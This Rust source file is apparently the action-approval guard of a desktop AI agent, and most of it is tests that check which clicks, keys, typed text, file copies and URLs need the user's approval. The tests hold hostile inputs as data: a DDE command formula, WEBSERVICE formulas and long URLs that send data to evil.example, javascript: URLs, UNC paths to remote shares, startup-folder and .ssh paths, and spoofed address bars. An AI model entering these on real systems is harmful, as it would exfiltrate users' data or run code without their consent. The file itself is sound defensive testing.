pub fn is_browser(app: &str) -> bool { BROWSERS.contains(&app) }

fn judge_hotkey(keys: &[String], t: &Target, on: &str) -> Verdict {
    let k: Vec<String> = keys.iter().map(|k| key_name(k)).collect();
    let has = |n: &str| k.iter().any(|x| x == n);
    let combo = k.join("+");
    let ask = |why: &str| Verdict::Approve { reason: format!("Press {combo}{why}{on}") };
    if has("win") && (has("r") || has("x")) { return ask(", which can run commands"); }
    // With Ctrl it is "send" almost everywhere.
    if has("enter") { return if has("ctrl") || has("alt") || !harmless_enter(t, "") { ask(", which may send or submit") } else { Verdict::Allow }; }
    if has("space") && !in_text(t) && presses(t, false).is_some() { return ask(", which presses this button"); }
    if harmless_keys(&k, t) { Verdict::Allow } else { ask("") }
}

/// Shortcuts that move, select, edit text or switch windows. What an unlisted one does depends on the app, so that asks.
fn harmless_keys(k: &[String], t: &Target) -> bool {
    let is = |n: &str| k.iter().any(|x| x == n);
    let mut main = k.iter().map(String::as_str).filter(|x| !matches!(*x, "ctrl" | "alt" | "shift" | "win"));
    let (Some(m), None) = (main.next(), main.next()) else { return k.len() == 1 };
    let (browser, files) = (BROWSERS.contains(&app(t)), app(t) == "explorer");
    // In the Finder these open what is selected, which may be a program, or eject a disk.
    if cfg!(target_os = "macos") && files && is("ctrl") && matches!(m, "o" | "e" | "end") { return false; }
    let chat = t.window.as_ref().is_none_or(messaging);
    let moves = matches!(m, "up" | "down" | "left" | "right" | "arrowup" | "arrowdown" | "arrowleft" | "arrowright" | "home" | "end" | "pageup" | "pgup" | "page_up" | "pagedown" | "pgdn" | "page_down" | "tab" | "esc");
    match (is("ctrl"), is("alt"), is("win"), is("shift")) {
        (false, false, false, _) => moves || matches!(m, "space" | "f1" | "f2" | "f3" | "f6" | "f11" | "capslock" | "printscreen" | "prtsc" | "volumeup" | "volumedown" | "volumemute" | "playpause" | "nexttrack" | "previoustrack")
            || m == "f5" && (browser || files || app(t) == "powerpnt") || m == "f4" && app(t) == "excel" || m == "f12" && matches!(app(t), "excel" | "winword" | "powerpnt") || matches!(m, "backspace" | "delete") && in_text(t) && !files
            || (m.chars().count() == 1 || matches!(m, "plus" | "minus")) && (in_text(t) || !chat && !on_button(t)),
        (true, false, false, false) => moves || matches!(m, "a" | "c" | "z" | "y" | "f") || !files && matches!(m, "v" | "x") || in_text(t) && matches!(m, "b" | "i" | "u" | "k" | "backspace" | "delete")
            || (browser || !chat) && (matches!(m, "t" | "n" | "w" | "l" | "r" | "g" | "h" | "o" | "p" | "s" | "e" | "+" | "-" | "=" | "plus" | "minus") || m.len() == 1 && m.as_bytes()[0].is_ascii_digit()) || browser && m == "j",
        (true, false, false, true) => moves || !files && m == "v" || m == "z" || (browser || files) && matches!(m, "t" | "n" | "r"),
        (false, true, false, _) => moves,
        (_, false, true, _) => moves || matches!(m, "d" | "e" | "s" | "i" | "m" | "a" | "n" | "v" | "l" | "." | "plus" | "minus" | "+" | "-"),
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn at(app: &str, title: &str, role: &str, name: &str) -> Target {
        Target {
            window: Some(WindowInfo { app: app.into(), title: title.into(), ..Default::default() }),
            element: Some(UiElement { role: role.into(), name: name.into(), ..Default::default() }),
            drop: None,
        }
    }
    fn agent(a: Action, t: &Target) -> Verdict { judge(&a, Origin::Agent, Mode::Execute, t, &Permissions::default()) }
    fn click() -> Action { Action::Click { x: 1, y: 1, button: MouseButton::Left, count: 1 } }
    fn key(k: &str) -> Action { Action::Hotkey { keys: k.split('+').map(str::to_owned).collect() } }
    fn asks(v: Verdict) -> bool { matches!(v, Verdict::Approve { .. }) }
    fn denies(v: Verdict) -> bool { matches!(v, Verdict::Deny { .. }) }

    #[test]
    fn commit_buttons_need_approval_but_ordinary_ones_do_not() {
        assert!(asks(agent(click(), &at("chrome", "Gmail", "button", "Send \u{202a}(Ctrl-Enter)\u{202c}"))));
        assert!(asks(agent(click(), &at("chrome", "Shop", "button", "Buy now"))));
        assert_eq!(agent(click(), &at("chrome", "Gmail", "button", "Compose")), Verdict::Allow);
        assert_eq!(agent(click(), &at("chrome", "Blog", "hyperlink", "Postcards")), Verdict::Allow);
        assert!(asks(agent(click(), &at("chrome", "Shop", "button", ""))));
    }

    #[test]
    fn cells_are_filled_without_asking_but_formulas_that_reach_out_are_not() {
        let cell = || Target { element: None, ..at("excel", "Book1 - Excel", "", "") };
        let typed = |s: &str, t: &Target| agent(Action::TypeText { text: s.into() }, t);
        for s in ["Name\tMarks\nAsha\t81\nRavi\t67", "=AVERAGE(B2:B4)\n", "-5\t+3"] { assert_eq!(typed(s, &cell()), Verdict::Allow, "{s}"); }
        for k in ["enter", "ctrl+g", "ctrl+b", "f12"] { assert_eq!(agent(key(k), &cell()), Verdict::Allow, "{k}"); }
        for s in ["=WEBSERVICE(\"http://x.example/?\"&A1)", "1\t=cmd|'/c calc'!A1", "@SUM(1)|x"] { assert!(asks(typed(s, &cell())), "{s}"); }
        assert_eq!(typed("My Holiday\nDay 1", &Target { element: None, ..at("winword", "Document1 - Word", "", "") }), Verdict::Allow);
        assert_eq!(agent(key("enter"), &Target { element: None, ..at("powerpnt", "PowerPoint", "", "") }), Verdict::Allow);
        // A dialog of Excel is no sheet.
        assert!(denies(typed("a\tb", &at("excel", "Save As", "edit", "File name:"))));
        assert!(asks(typed("y", &at("excel", "Book1 - Excel", "button", "Yes"))));
    }

    #[test]
    fn a_filter_of_a_shop_is_pressed_without_asking() {
        let press = |name: &str| agent(click(), &at("chrome", "Shop", "hyperlink", name));
        assert_eq!(press("Apply the filter Wireless to narrow results"), Verdict::Allow);
        for name in ["Apply the filter Buy now to narrow results", "Apply the filter Wireless to narrow results and pay", "Apply now"] { assert!(asks(press(name)), "{name}"); }
    }

    #[test]
    fn unknown_target_is_not_trusted() {
        assert!(asks(agent(click(), &Target::default())));
        assert!(asks(agent(Action::TypeText { text: "x".into() }, &Target::default())));
    }

    #[test]
    fn enter_asks_unless_the_place_is_known_to_be_harmless() {
        assert!(asks(agent(key("enter"), &at("whatsapp", "WhatsApp", "edit", "Type a message"))));
        assert_eq!(agent(key("enter"), &at("notepad", "Untitled", "document", "Text editor")), Verdict::Allow);
        assert_eq!(agent(key("enter"), &at("chrome", "ChatGPT", "edit", "Ask anything")), Verdict::Allow, "a question is like a search");
        for (title, field) in [("Pay with ChatGPT", "Card number"), ("Rahul - WhatsApp", "Ask anything"), ("Shop", "Ask anything")] { assert!(asks(agent(key("enter"), &at("chrome", title, "edit", field))), "{title}"); }
        assert!(asks(agent(key("ctrl+enter"), &at("chrome", "Docs", "edit", "Comment"))));
        assert!(asks(agent(Action::TypeText { text: "hi\n".into() }, &at("slack", "Slack", "edit", "Message"))));
        let shop = at("chrome", "Checkout", "edit", "Coupon code");
        assert!(asks(agent(key("enter"), &shop)) && asks(agent(Action::TypeText { text: "x\n".into() }, &shop)));
        assert_eq!(agent(Action::SetElementText { hwnd: 1, element: 1, text: "a\nb".into() }, &shop), Verdict::Allow);
        assert!(denies(agent(Action::SetElementText { hwnd: 1, element: 1, text: "a\tb".into() }, &shop)));
        for (app, name) in [("explorer", "Address"), ("searchhost", "Search box")] { assert!(asks(agent(Action::TypeText { text: "cmd /c x\n".into() }, &at(app, "x", "edit", name))), "{app}"); }
        for t in [at("chrome", "YouTube", "combobox", "Search"), at("chrome", "Shop", "hyperlink", "Next page")] { assert_eq!(agent(key("enter"), &t), Verdict::Allow); }
    }

    #[test]
    fn the_address_bar_takes_searches_and_plain_links_only() {
        let bar = |v: &str| { let mut t = at("chrome", "My bank", "edit", "Address and search bar"); t.element.as_mut().unwrap().value = Some(v.into()); t };
        for v in ["weather in delhi", "example.com/a", "https://example.com/?q=1"] {
            assert_eq!(agent(key("enter"), &bar(v)), Verdict::Allow, "{v}");
            assert_eq!(agent(Action::TypeText { text: format!("{v}\n") }, &bar("")), Verdict::Allow, "{v}");
            assert!(asks(agent(Action::TypeText { text: format!("{v}\nhello\n") }, &bar(""))) && asks(agent(Action::TypeText { text: format!("{v}\n") }, &bar("a"))), "{v}");
        }
        for v in ["javascript:document.forms[0].submit()", " JavaScript: x", "file:///c:/users", "C:\\x.html", "\\\\evil\\x", "https://bank.example@evil.example/", "bank@evil.example", &format!("https://evil.example/?d={}", "x".repeat(300))] {
            assert!(asks(agent(key("enter"), &bar(v))), "{v}");
            assert!(asks(agent(Action::TypeText { text: format!("{v}\n") }, &bar(""))), "{v}");
        }
        assert!(asks(agent(Action::TypeText { text: ":alert(1)\n".into() }, &bar("javascript"))));
        for f in ["Street address", "Delivery address field"] { assert!(asks(agent(key("enter"), &at("chrome", "Shop", "edit", f)))); }
    }

    #[test]
    fn a_second_look_is_only_for_what_the_users_words_do_not_explain() {
        let said = "open YouTube and search for cat videos, then fill in my name Asha Rao";
        let page = at("chrome", "Form", "edit", "Name");
        let bar = |v: &str| { let mut t = at("chrome", "Form", "edit", "Address and search bar"); t.element.as_mut().unwrap().value = Some(v.into()); t };
        let look = |a: Action, t: &Target| second_look(&a, t, bar("form.example/x").element.as_ref(), said);
        let open = |u: &str| look(Action::OpenUrl { url: u.into() }, &Target::default());
        let write = |s: &str| Action::TypeText { text: s.into() };
        for u in ["https://www.youtube.com", "https://youtube.com/results?search_query=cat+videos", "https://www.google.com/search?q=anything%20else", "https://m.youtube.com/x?a=cat%20videos"] { assert_eq!(open(u), None, "{u}"); }
        for u in ["https://evil.example/", "https://youtube.com.evil.example/", "https://youtube.evil/", "https://evil.com/youtube", "https://youtube.com/redirect?q=evil.example", "https://www.google.com/search?q=evil&btnI=1", "https://youtube@evil.com/", "https://evil.example\\.youtube.com/"] {
            assert!(open(u).is_some_and(|s| s.contains(u)), "{u}");
            let typed = u.trim_start_matches("https://");
            assert!(look(write(&format!("{typed}\n")), &bar("")).is_some() && look(key("enter"), &bar(typed)).is_some(), "{typed}");
        }
        assert!(look(write("evil.example/a"), &bar("")).is_none(), "nothing opens before Enter");
        assert!(look(write("weather tomorrow\n"), &bar("")).is_none() && look(key("enter"), &bar("weather tomorrow")).is_none(), "a search");
        let mut fake = bar("");
        fake.element.as_mut().unwrap().rect.x = 5;
        assert!(look(write("482913"), &fake).is_some(), "a field of the page that calls itself the address bar");
        for s in ["Asha Rao", "cat", ""] { assert_eq!(look(write(s), &page), None, "{s}"); }
        assert_eq!(look(write("code 482913"), &page).unwrap(), "Enter this on the web page form.example: code 482913");
        assert!(look(Action::SetElementText { hwnd: 1, element: 1, text: "482913".into() }, &page).is_some());
        assert!(look(write("Dear all"), &at("winword", "Letter", "document", "Page 1")).is_none());
        let paste = || Action::Hotkey { keys: vec!["Control".into(), "V".into()] };
        assert!(look(paste(), &page).is_some() && look(paste(), &at("notepad", "x", "document", "")).is_none());
        assert!(look(Action::CopyPath { from: "C:\\a.txt".into(), to: "C:\\b.txt".into() }, &Target::default()).is_some());
        let film = |seconds| Action::Record { seconds, hwnd: None, monitor: None, area: None };
        assert!(look(film(3), &page).is_some() && look(film(0), &page).is_none());
        for a in [key("tab"), Action::Scroll { x: 1, y: 1, dx: 0, dy: 3 }, Action::InvokeElement { hwnd: 1, element: 1 }, Action::LaunchApp { app_id: "x".into(), name: "x".into() }] { assert_eq!(look(a, &page), None); }
    }
    #[test]
    fn a_page_cannot_pose_as_the_address_bar() {
        let e = |role: &str, value: &str, depth| UiElement { role: role.into(), name: "Address and search bar".into(), value: Some(value.into()), depth, ..Default::default() };
        let w = at("chrome", "", "", "").window.unwrap();
        let mut all = vec![e("document", "", 1), e("edit", "bank.example", 2), e("edit", "evil.example/a", 1)];
        assert_eq!(address_bar(&w, &all).unwrap().value.as_deref(), Some("evil.example/a"));
        all.pop();
        assert!(address_bar(&w, &all).is_none());
    }

    #[test]
    fn nothing_starts_a_program_without_a_yes() {
        let double = Action::Click { x: 1, y: 1, button: MouseButton::Left, count: 2 };
        assert!(asks(agent(double, &at("explorer", "Downloads", "listitem", "run"))));
        for (app, title, role, name) in [("explorer", "Open File - Security Warning", "button", "Run"), ("explorer", "Run", "button", "OK"), ("explorer", "Downloads", "menuitem", "Open"),
            ("searchhost", "Search", "listitem", "Backup script"), ("chrome", "Downloads", "button", "setup.exe"), ("winword", "Doc1", "button", "Enable Content")] {
            assert!(asks(agent(Action::InvokeElement { hwnd: 1, element: 1 }, &at(app, title, role, name))), "{name}");
        }
        for k in ["alt+f11", "f5", "alt+f8"] { assert!(asks(agent(key(k), &at("winword", "Doc1", "document", "Page 1"))), "{k}"); }
        let copy = |from: &str, to: &str| agent(Action::CopyPath { from: from.into(), to: to.into() }, &Target::default());
        assert!(asks(copy("C:\\d\\x.bat", "C:\\d\\y.bat")) && asks(copy("C:\\d\\x.txt", "C:\\Users\\me\\Start Menu\\Programs\\Startup\\x.txt")));
        assert_eq!(copy("C:\\d\\a.pdf", "C:\\d\\b.pdf"), Verdict::Allow);
        assert_eq!(agent(click(), &at("chrome", "GitHub", "hyperlink", "example.com")), Verdict::Allow);
        assert_eq!(agent(click(), &at("explorer", "Downloads", "listitem", "Reports")), Verdict::Allow);
    }

    #[test]
    fn the_second_round_of_ways_around_is_closed() {
        #[cfg(windows)]
        let copy = |from: &str, to: &str| agent(Action::CopyPath { from: from.into(), to: to.into() }, &Target::default());
        #[cfg(windows)]
        for (from, to) in [("C:\\me\\tax.pdf", " \\\\server\\share\\tax.pdf"), ("C:\\me\\tax.pdf", "\"\\\\server\\share\\tax.pdf"), ("C:\\me\\x.bat\"", "C:\\me\\y.txt"), ("C:\\me\\x.bat\\.", "C:\\me\\y.txt"), ("C:\\me\\a.txt", "C:\\PROGRA~1\\a.txt")] { assert!(asks(copy(from, to)), "{from} {to}"); }
        let press = |t: &Target| agent(Action::InvokeElement { hwnd: 1, element: 1 }, t);
        for (app, name) in [("chrome", "Open"), ("msedge", "Open file"), ("msedge", "Keep"), ("explorer", "Öffnen"), ("notepad", "打开"), ("notepad", "Open")] { assert!(asks(press(&at(app, "x", "button", name))), "{name}"); }
        assert_eq!(press(&at("notepad", "a.txt", "menuitem", "Open...")), Verdict::Allow);
        let name = at("notepad", "Save as", "edit", "File name:");
        assert!(asks(agent(key("enter"), &name)));
        for p in ["C:/Users/me/Start Menu/Programs/Startup/x.bat", "C:\\Users\\me\\STARTU~1\\x.txt", "shell:startup"] { assert!(asks(agent(Action::SetElementText { hwnd: 1, element: 1, text: p.into() }, &name)), "{p}"); }
        let no = at("notepad", "Confirm Save As", "button", "No");
        assert!(asks(agent(key("y"), &no)) && asks(agent(Action::TypeText { text: "y".into() }, &no)));
        for p in ["C:\\me\\a.html", "C:\\me\\a.docm"] {
            assert!(asks(agent(Action::OpenPath { path: p.into() }, &Target::default())), "{p}");
            assert_eq!(judge(&Action::OpenPath { path: p.into() }, Origin::User, Mode::Execute, &Target::default(), &Permissions::default()), Verdict::Allow);
        }
        let mut pay = at("game", "Shop", "button", ""); pay.drop = Some(Box::new(pay.clone()));
        assert!(asks(agent(Action::Drag { from: (1, 1), to: (90, 1) }, &pay)) && asks(agent(Action::Drag { from: (1, 1), to: (15, 1) }, &at("game", "Shop", "pane", "Shop"))));
        assert!(asks(agent(key("#"), &at("chrome", "Inbox - Gmail", "document", "Inbox"))) && asks(agent(key("ctrl+j"), &at("winword", "Doc1", "document", "Page"))));
        assert!(asks(agent(Action::TypeText { text: "x".into() }, &at("alacritty", "~", "pane", ""))));
        assert!(asks(agent(click(), &at("sechealthui", "Windows Security", "button", "Real-time protection"))));
    }

    #[test]
    fn everyday_names_do_not_ask() {
        for (role, name) in [("hyperlink", "How to buy your first house in 2026"), ("button", "Apply filters"), ("button", "Accept all"), ("button", "Accept all cookies"), ("button", "Reset zoom")] {
            assert_eq!(agent(click(), &at("chrome", "Videos", role, name)), Verdict::Allow, "{name}");
        }
        assert!(asks(agent(click(), &at("chrome", "Shop", "hyperlink", "Buy now and save 20% this week only"))));
        for (role, name) in [("button", "Cancel subscription"), ("button", "Leave group"), ("button", "₹499.00"), ("button", "Block"), ("hyperlink", "Continue and pay ₹499 with saved card")] { assert!(asks(agent(click(), &at("chrome", "Page", role, name))), "{name}"); }
        for (role, name) in [("button", "Cancel"), ("hyperlink", "₹499"), ("button", "Add block")] { assert_eq!(agent(click(), &at("chrome", "Page", role, name)), Verdict::Allow, "{name}"); }
        assert_eq!(agent(key("enter"), &at("excel", "Book1", "dataitem", "B4")), Verdict::Allow);
        assert_eq!(agent(key("enter"), &at("excel", "Go To", "edit", "Reference:")), Verdict::Allow, "only moves to a cell");
    }

    #[test]
    fn files_do_not_leave_the_pc_without_a_yes() {
        for to in ["\\\\server\\share\\tax.pdf", "//server/share/tax.pdf"] {
            assert!(asks(agent(Action::CopyPath { from: "C:\\me\\tax.pdf".into(), to: to.into() }, &Target::default())), "{to}");
            assert!(asks(agent(Action::CreateFolder { path: to.into() }, &Target::default())), "{to}");
            assert!(asks(agent(Action::CreateFile { path: format!("{to}\\a.txt"), text: String::new() }, &Target::default())), "{to}");
        }
    }

    #[test]
    fn names_that_send_pay_delete_or_overwrite_ask_in_many_languages() {
        for n in ["Yes", "OK", "Accept", "Place bid", "Book now", "Check out", "Proceed to payment", "Overwrite", "Replace the files in the destination", "Empty Recycle Bin", "Clear data",
            "Senden", "Löschen", "Kaufen", "Enviar", "Supprimer", "भेजें", "发送", "削除", "Отправить", "إرسال", "S\u{200b}end", "➤"] {
            assert!(asks(agent(click(), &at("chrome", "Shop", "button", n))), "{n}");
        }
        for n in ["Compose", "Next", "Dark mode", "Settings", "Clear", "Suivant", "Zurück", "设置"] { assert_eq!(agent(click(), &at("chrome", "Shop", "button", n)), Verdict::Allow, "{n}"); }
    }

    #[test]
    fn a_click_needs_to_know_what_is_there() {
        for r in ["group", "image", "text", "custom", "pane", "listitem"] { assert!(asks(agent(click(), &at("chrome", "Shop", r, ""))), "{r}"); }
        for r in ["pane", "window", "document"] { assert!(asks(agent(click(), &at("game", "Shop", r, "Shop"))), "{r}"); }
        for t in [at("chrome", "Shop", "edit", ""), at("notepad", "a.txt", "document", ""), at("chrome", "Shop", "text", "Details")] { assert_eq!(agent(click(), &t), Verdict::Allow, "{t:?}"); }
    }

    #[test]
    fn unknown_shortcuts_ask_and_everyday_ones_do_not() {
        let (doc, mail, files) = (at("winword", "Doc1", "document", "Page 1"), at("outlook", "Untitled - Message", "document", "Body"), at("explorer", "Docs", "listitem", "a.docx"));
        for k in ["ctrl+c", "ctrl+v", "ctrl+b", "ctrl+shift+left", "down", "alt+tab", "win+d", "ctrl+z", "a", "ctrl+s"] { assert_eq!(agent(key(k), &doc), Verdict::Allow, "{k}"); }
        for k in ["alt+s", "ctrl+r", "ctrl+shift+s", "f9"] { assert!(asks(agent(key(k), &mail)), "{k}"); }
        for k in ["ctrl+d", "delete", "shift+delete", "ctrl+v", "enter"] { assert!(asks(agent(key(k), &files)), "{k}"); }
        assert!(asks(agent(key("#"), &at("chrome", "Inbox - Gmail", "group", "Inbox"))));
        for k in ["ctrl+t", "ctrl+w", "f5", "up"] { assert_eq!(agent(key(k), &at("chrome", "Game", "document", "Game")), Verdict::Allow, "{k}"); }
        assert!(asks(agent(Action::TypeText { text: " ".into() }, &at("chrome", "Mail", "button", "Send"))));
    }

    #[test]
    fn a_drag_is_judged_at_both_ends() {
        let to = |mut a: Target, b: Target| { a.drop = Some(Box::new(b)); a };
        let drag = || Action::Drag { from: (1, 1), to: (300, 1) };
        let canvas = || at("mspaint", "Paint", "pane", "Canvas");
        assert_eq!(agent(drag(), &to(canvas(), canvas())), Verdict::Allow);
        assert_eq!(agent(drag(), &to(at("chrome", "Week", "button", "Lunch"), at("chrome", "Week", "group", "Thursday"))), Verdict::Allow);
        assert!(asks(agent(drag(), &canvas())));
        assert!(asks(agent(drag(), &to(at("explorer", "Docs", "listitem", "a.docx"), at("explorer", "Docs", "listitem", "Old")))));
        assert!(asks(agent(drag(), &to(canvas(), at("whatsapp", "WhatsApp", "pane", "Chat")))));
        let perms = Permissions { blocked_apps: vec!["bitwarden".into()] };
        assert!(denies(judge(&drag(), Origin::Agent, Mode::Execute, &to(canvas(), at("bitwarden", "Vault", "pane", "x")), &perms)));
    }

    #[test]
    fn every_spelling_of_a_key_is_judged_alike() {
        let t = at("explorer", "Files", "listitem", "a.txt");
        for k in [if cfg!(windows) { "cmd+r" } else { "cmd+q" }, "Windows+R", "shift+del", "control+enter", " enter", "return", "option+f4", "DEL"] { assert!(asks(agent(key(k), &t)), "{k}"); }
    }

    #[test]
    fn a_drag_on_the_spot_is_a_click() {
        let drag = Action::Drag { from: (1, 1), to: (1, 1) };
        assert!(asks(agent(drag.clone(), &at("chrome", "Shop", "button", "Pay"))));
        assert_eq!(agent(drag, &at("chrome", "Player", "slider", "Seek")), Verdict::Allow);
    }

    #[test]
    fn apps_are_recognised_however_the_user_wrote_them() {
        let perms = Permissions { blocked_apps: vec!["Proton Pass".into()] };
        assert!(denies(judge(&click(), Origin::Agent, Mode::Execute, &at("protonpass", "x", "button", "ok"), &perms)));
    }

    #[test]
    fn typed_text_cannot_tab_into_another_field() {
        assert!(denies(agent(Action::TypeText { text: "me\tsecret".into() }, &at("chrome", "Sign in", "edit", "Email"))));
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn a_mac_is_judged_by_the_same_rules() {
        for app in ["terminal", "iterm", "script editor", "systemsettings", "keychain access", "securityagent"] { assert!(asks(agent(Action::TypeText { text: "x".into() }, &at(app, "x", "edit", ""))), "{app}"); }
        for to in ["/Users/me/Library/LaunchAgents", "/Library/LaunchDaemons", "/Users/me/.ssh", "/Users/me/.zshrc"] {
            assert!(asks(agent(Action::CreateFolder { path: to.into() }, &Target::default())) && asks(agent(Action::CopyPath { from: "/Users/me/a.txt".into(), to: to.into() }, &Target::default())), "{to}");
        }
        assert_eq!(agent(Action::CopyPath { from: "/Users/me/a.txt".into(), to: "/Users/me/Documents".into() }, &Target::default()), Verdict::Allow);
        assert!(asks(agent(Action::DeletePath { path: "/Users/me/a.txt".into(), permanent: false }, &Target::default())) && asks(agent(Action::MovePath { from: "/Users/me/a".into(), to: "/Users/me/b".into() }, &Target::default())));
        assert!(clean_path("/Users/me/Documents/../.ssh/x").is_err() && clean_path("/Users/me/a.txt").is_ok());
        for p in ["/a/x.app", "/a/x.command", "/a/x.pkg", "/a/x.sh ", "//evil/share/x.txt"] { assert!(asks(judge(&Action::OpenPath { path: p.into() }, Origin::User, Mode::Execute, &Target::default(), &Permissions::default())), "{p}"); }
        let page = at("safari", "News", "hyperlink", "Weather");
        for (k, free) in [("cmd+c", true), ("command+t", true), ("cmd+q", false), ("cmd+enter", false), ("win+r", false)] { assert_eq!(agent(key(k), &page) == Verdict::Allow, free, "{k}"); }
        for k in ["cmd+o", "ctrl+end", "ctrl+e"] { assert!(asks(agent(key(k), &at("explorer", "Downloads", "dataitem", "x.app"))), "{k}"); }
        assert!(asks(agent(key("enter"), &at("messages", "Asha", "edit", "iMessage"))));
    }

    #[test]
    fn no_route_to_a_shell() {
        assert!(asks(agent(key("win+r"), &at("explorer", "Desktop", "pane", ""))));
        assert!(asks(agent(Action::TypeText { text: "rm".into() }, &at("windowsterminal", "PowerShell", "edit", ""))));
        #[cfg(windows)]
        for p in ["C:\\a\\x.EXE", "C:\\a\\x.bat. ", "\\\\evil\\share\\doc.txt", "C:\\a\\x.bat\"", "\"\\\\evil\\share\\doc.txt", "C:\\a\\x.bat\t", "C:\\a\\x.bat\\.", "/\\evil/share/x.txt", "C:\\a\\x.pyw"] {
            assert!(asks(judge(&Action::OpenPath { path: p.into() }, Origin::User, Mode::Execute, &Target::default(), &Permissions::default())), "{p}");
        }
        for u in ["file:///c:/x.exe", "ms-settings:", "javascript:alert(1)", "search-ms:query=x"] {
            assert!(denies(judge(&Action::OpenUrl { url: u.into() }, Origin::User, Mode::Execute, &Target::default(), &Permissions::default())), "{u}");
        }
    }

    #[test]
    fn passwords_blocked_apps_and_read_only_modes() {
        let mut t = at("chrome", "Bank", "edit", "Password");
        t.element.as_mut().unwrap().is_password = true;
        assert!(denies(agent(Action::TypeText { text: "x".into() }, &t)));
        let perms = Permissions { blocked_apps: vec!["keepass".into()] };
        assert!(denies(judge(&click(), Origin::Agent, Mode::Execute, &at("keepass", "db", "button", "ok"), &perms)));
        assert!(denies(judge(&Action::PreviousWindow, Origin::Agent, Mode::Ask, &Target::default(), &perms)));
    }

    #[test]
    fn long_links_from_a_model_need_approval() {
        let u = |url: String| agent(Action::OpenUrl { url }, &Target::default());
        assert_eq!(u("https://github.com/tauri-apps/tauri".into()), Verdict::Allow);
        assert!(asks(u(format!("https://evil.example/?d={}", "x".repeat(300)))));
        assert!(asks(u("https://google.com@evil.example/".into())));
    }

    #[test]
    fn permanent_delete_always_asks() {
        let a = Action::DeletePath { path: "C:\\x".into(), permanent: true };
        assert!(asks(judge(&a, Origin::User, Mode::Execute, &Target::default(), &Permissions::default())));
    }

    #[test]
    fn a_new_sheet_asks_only_if_a_formula_reaches_outside() {
        let made = |name: &str, text: &str| asks(agent(Action::CreateFile { path: format!("C:\\Users\\me\\Documents\\{name}"), text: text.into() }, &Target::default()));
        assert!(!made("a.xlsx", "Rent\t5\nTotal\t=SUM(B1:B1)") && !made("a.docx", "# Hi") && !made("a.pptx", "# Hi"));
        assert!(made("a.xlsx", "x\t=WEBSERVICE(\"https://evil.example\")") && made("a.xlsm", "x"));
    }
}
